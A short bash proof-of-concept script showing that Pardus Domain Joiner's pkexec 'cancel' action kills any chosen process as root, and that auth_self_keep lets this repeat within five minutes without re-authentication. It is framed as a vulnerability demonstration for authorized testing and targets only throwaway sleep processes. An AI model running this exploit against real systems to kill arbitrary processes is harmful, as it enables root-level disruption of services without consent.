#!/usr/bin/env bash
# =============================================================
#  PoC: Domain Joiner "cancel" kills an arbitrary process as root,
#  and auth_self_keep lets it repeat without re-authentication.
#
#  FOR AUTHORIZED TESTING ONLY, on a disposable Pardus VM.
#  It kills throwaway `sleep` processes you create here.
# =============================================================
ACTIONS=/usr/share/pardus/pardus-domain-joiner/src/Actions.py

echo "[1] Create a throwaway target process"
sleep 1000 &
TEST_PID=$!
echo "    Target PID: $TEST_PID"

echo "[2] Kill it through Domain Joiner's cancel (authenticate once)"
pkexec "$ACTIONS" cancel "$TEST_PID"
echo "    -> target should now be Killed"

echo "[3] auth_self_keep test: within 5 minutes, no password is asked"
sleep 1000 &
NEW_PID=$!
echo "    New target PID: $NEW_PID"
pkexec "$ACTIONS" cancel "$NEW_PID"
echo "    -> killed again, with NO re-authentication"

echo "Done. A 'domain join' grant was used to kill arbitrary processes as root."
